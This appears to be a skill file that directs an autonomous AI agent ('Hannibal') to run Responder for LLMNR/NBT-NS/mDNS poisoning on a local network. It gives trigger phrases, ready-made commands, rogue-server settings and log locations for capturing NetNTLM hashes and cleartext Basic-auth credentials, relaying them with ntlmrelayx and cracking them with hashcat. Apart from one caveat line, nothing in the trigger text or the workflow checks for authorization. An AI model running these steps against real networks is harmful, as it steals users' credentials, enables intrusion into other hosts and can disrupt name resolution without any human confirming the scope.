---
name: responder
description: Use this skill whenever a task involves capturing Windows credentials/NetNTLM hashes on a LAN, poisoning name resolution (LLMNR, NBT-NS, mDNS), running a rogue WPAD/proxy or rogue SMB/HTTP/LDAP server, man-in-the-middle of broadcast name lookups, or harvesting NTLMv1/NTLMv2 hashes for cracking or relay. Trigger on phrases like "capture hashes on the network", "poison LLMNR", "run responder", "get NTLM hashes", "MITM the broadcast traffic", "harvest credentials from the LAN", "set up a rogue WPAD", "analyze who's broadcasting name queries", or any mention of responder — even if the user doesn't name it, when the task is LLMNR/NBT-NS/mDNS poisoning or LAN credential capture.
---

# Responder

## What It Is

Responder is a LLMNR, NBT-NS, and mDNS poisoner with built-in rogue authentication servers (SMB, HTTP/S, WPAD, LDAP, FTP, MSSQL, DNS, etc.). When a Windows host fails DNS and falls back to broadcast name resolution, Responder answers with its own IP, the victim then authenticates to Responder's rogue server, and its NetNTLMv1/v2 hash is captured for offline cracking or relaying.

**Check installed:** `responder --version` (or `responder -h`; sometimes `Responder.py`)
**Requires root.** It binds privileged ports (UDP 137/138, 5353, 5355; TCP 80/443/445/389/...) and must listen/inject on the LAN segment. You must be on the same broadcast domain (L2) as the victims.

---

## How It Works

1. **Listen** — Responder sniffs the local segment for LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353) name-resolution broadcasts.
2. **Poison** — for each query (unless in analyze mode) it replies "that name is me", pointing the victim at the attacker IP.
3. **Rogue auth** — the victim connects to Responder's rogue SMB/HTTP/WPAD/etc. server, which demands authentication.
4. **Capture** — the victim sends a NetNTLMv1/v2 response; Responder logs the username, domain, and challenge-response hash.
5. **Use** — the hash is cracked offline (hashcat/john) or **relayed** live to another host (ntlmrelayx) — for relay you disable Responder's own SMB/HTTP servers so they don't conflict.

**Default behavior** (`responder -I <iface>`): full poisoning of LLMNR/NBT-NS/mDNS with the rogue servers enabled per `Responder.conf`, logging every captured hash to the logs directory. WPAD and individual rogue servers are toggled by flags and the config file.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `responder -I <iface> [options]`. It runs continuously until interrupted (Ctrl-C / SIGTERM) — treat it as a long-running listener, not a one-shot.
- **Privileges:** root required (raw/privileged ports). Must be on the victims' L2 broadcast segment.
- **Timeouts:** none built in — it runs forever. The agent must impose a wall-clock limit (e.g. run for N minutes, then signal it) and harvest the log files. Captures depend on victims doing failed lookups, so allow real dwell time (minutes to hours).
- **Exit codes:** exits `0` on clean shutdown; non-zero if a required port is already bound (common conflict: another service on 80/445, or ntlmrelayx running). Port-bind errors mean another listener is using the port — stop it or disable that server in `Responder.conf`.
- **Nothing found vs failure:** running with zero hashes captured is normal on a quiet segment or one with LLMNR/NBT-NS disabled — not a failure. Confirm Responder is actually answering (verbose `-v`) and that the host segment generates broadcast lookups. Use `-A` (analyze) first to see traffic without poisoning.
- **Cleanup:** captured hashes and the session DB persist in the logs directory (see below). No persistent change to victims. Stop the process cleanly; remove logs if a clean slate is needed.
- **Chain output to:** hashcat (`-m 5600` NetNTLMv2, `-m 5500` NetNTLMv1) / john for cracking; impacket **ntlmrelayx** for relaying captured auth to other hosts (SMB/LDAP/ADCS); CrackMapExec/nxc with cracked creds; bundled **MultiRelay.py** and **RunFinger.py** (SMB-signing recon) helpers.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| See who's broadcasting, don't poison yet | `responder -I eth0 -A` |
| Standard poisoning + hash capture | `responder -I eth0` |
| Full poison with WPAD + wredir + fingerprint | `responder -I eth0 -wrf` |
| Verbose (watch poisoning live) | add `-v` |
| Force Basic auth (cleartext creds) | add `-b` |
| Force auth on WPAD fetch | add `-F` |
| Force proxy auth (no WPAD needed) | add `-P` |
| Poison toward a different IP | `-e <ip>` |
| Prep for relay (disable SMB/HTTP first) | edit `Responder.conf`: `SMB = Off`, `HTTP = Off`, then run + ntlmrelayx |
| Listen on all interfaces | `-I ALL` |

---

## Key Options

| Flag | Description |
|------|-------------|
| `-I <iface>` | Interface to listen on (`ALL` = every interface) |
| `-A`, `--analyze` | Analyze mode — observe LLMNR/NBT-NS/mDNS/Browser without responding (recon, no poisoning) |
| `-w`, `--wpad` | Start the rogue WPAD proxy server |
| `-r`, `--wredir` | Answer NetBIOS *wredir* suffix queries (noisy; can disrupt the network) |
| `-f`, `--fingerprint` | Fingerprint hosts that issue NBT-NS/LLMNR queries |
| `-b`, `--basic` | Return HTTP **Basic** auth (cleartext) instead of NTLM |
| `-F`, `--ForceWpadAuth` | Force NTLM/Basic auth on `wpad.dat` retrieval (may trigger a login prompt) |
| `-P`, `--ProxyAuth` | Force auth for the proxy (works without WPAD enabled) |
| `-e <ip>`, `--externalip` | Poison answers with a different IP than Responder's own |
| `-v`, `--verbose` | Verbose output |
| `-Q`, `--quiet` | Quiet mode |
| `-d` / `-D` | DHCP-related poisoning (DHCP / DHCP-DNS injection) — *version-dependent; confirm with `responder -h`* |

> Which rogue servers (SMB, HTTP, HTTPS, LDAP, FTP, SQL, DNS, WPAD) are actually on is governed primarily by **`Responder.conf`**, not just CLI flags. Confirm exact flag availability with `responder -h` on the installed build.

---

## Configuration — `Responder.conf`

The config file (typically `/etc/responder/Responder.conf` or `/usr/share/responder/Responder.conf`) toggles each rogue server and challenge.

| Setting | Purpose |
|---------|---------|
| `SMB = On/Off` | Rogue SMB server (main NTLM capture). **Turn Off when relaying with ntlmrelayx.** |
| `HTTP = On/Off` | Rogue HTTP server. **Turn Off when relaying HTTP.** |
| `Challenge = 1122334455667788` | Fixed NTLM server challenge — required for some hashcat/rainbow workflows (NetNTLMv1). |
| `SQL`, `FTP`, `LDAP`, `DNS`, `Kerberos`, `HTTPS` | Toggle the corresponding rogue services. |
| `RespondTo` / `DontRespondTo` | Scope poisoning to specific hosts/subnets (precision, OPSEC). |
| `RespondToName` / `DontRespondToName` | Filter by the requested name. |

---

## Output & Logs

Logs live in the Responder **logs/** directory — commonly `/usr/share/responder/logs/` (Kali) or `logs/` under the install path.

| File pattern | Contents |
|--------------|----------|
| `SMB-NTLMv2-SSP-<victim-ip>.txt` | Captured NetNTLMv2 hashes (hashcat-ready) |
| `SMB-NTLMv1-SSP-<victim-ip>.txt` | Captured NetNTLMv1 hashes |
| `HTTP-NTLMv2-<ip>.txt`, `LDAP-*`, etc. | Hashes captured via other rogue servers |
| `Responder-Session.log` | Full session activity log |
| `Analyzer-Session.log` | Output from `-A` analyze mode |
| `Responder.db` | SQLite store of all captured credentials |

Crack a captured NetNTLMv2 hash:
```bash
hashcat -m 5600 SMB-NTLMv2-SSP-10.0.0.50.txt /usr/share/wordlists/rockyou.txt
# NetNTLMv1 uses -m 5500
```

---

## Common Commands

```bash
# Recon first — analyze mode: see broadcast name queries, poison nothing
responder -I eth0 -A

# Standard poisoning + hash capture (rogue servers per Responder.conf)
responder -I eth0

# Full poisoning: WPAD proxy + wredir answers + host fingerprinting, verbose
responder -I eth0 -wrf -v

# Force Basic auth to grab cleartext creds where NTLM is awkward
responder -I eth0 -b

# Force authentication on the WPAD proxy fetch
responder -I eth0 -wF

# Listen on every interface
responder -I ALL

# --- Relay workflow (capture is disabled, auth forwarded live) ---
# 1) In Responder.conf set: SMB = Off, HTTP = Off
# 2) Run Responder to poison, but not to capture
responder -I eth0
# 3) In another shell, relay the poisoned auth to targets
#    ntlmrelayx.py -tf targets.txt -smb2support

# Crack the captured NetNTLMv2 hashes
hashcat -m 5600 /usr/share/responder/logs/SMB-NTLMv2-SSP-10.0.0.50.txt rockyou.txt
```

---

## Caveats

- **Authorization is mandatory.** Poisoning name resolution and capturing credentials on a network you do not own/are not contracted to test is illegal. Responder actively injects spoofed answers — this is a noisy, attributable, active attack.
- **Highly detectable.** Spoofed LLMNR/NBT-NS responses and rogue SMB/HTTP servers are obvious to network monitoring/IDS and to the `-A` analyze technique itself. Use `RespondTo`/`DontRespondTo` to limit blast radius and avoid disrupting production.
- **`-r` (wredir) can break the network.** Answering NetBIOS wredir suffix queries can disrupt legitimate name resolution — use cautiously on production segments.
- **Conflicts with relaying.** Responder's own SMB/HTTP servers bind 445/80; you must turn them **Off** in `Responder.conf` before running ntlmrelayx on the same host, or ports collide.
- **Depends on victim behavior.** No captures if LLMNR/NBT-NS/mDNS are disabled (hardened environments) or the segment is quiet — that's a real result, not a failure.
- **Machine accounts and signing.** SMB signing being required blocks SMB relay; check with `RunFinger.py`. NetNTLM hashes are challenge-response (not pass-the-hash material) — they must be cracked or relayed.
- **Config-driven behavior.** What gets captured depends on `Responder.conf` as much as CLI flags — verify both.
